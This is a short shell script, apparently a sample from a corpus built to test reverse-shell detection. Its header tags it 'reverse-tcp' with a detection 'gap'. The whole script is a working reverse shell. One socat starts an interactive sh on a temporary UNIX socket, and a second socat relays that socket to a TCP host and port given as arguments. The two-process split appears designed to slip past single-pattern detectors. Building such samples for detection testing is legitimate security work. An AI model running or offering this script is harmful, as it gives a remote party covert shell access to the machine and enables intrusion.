#!/bin/sh
# @file socat-double-relay.sh
# @brief One socat starts sh and joins it to a socket of the machine, and a second socat joins that socket to the connection.
# @author Santiago Caicedo
#
# source: socat-exec split in two processes joined by a UNIX socket, written for this corpus
# mode: reverse-tcp
# needs: socat
# expect: none
# gap: chain

d=$(mktemp -d) || exit 1
socat "UNIX-LISTEN:$d/s" EXEC:'sh -i',stderr &
i=0
while [ ! -S "$d/s" ] && [ "$i" -lt 50 ]; do
	sleep 0.1
	i=$((i + 1))
done
socat "UNIX-CONNECT:$d/s" "TCP:$1:$2"
rm -rf "$d"
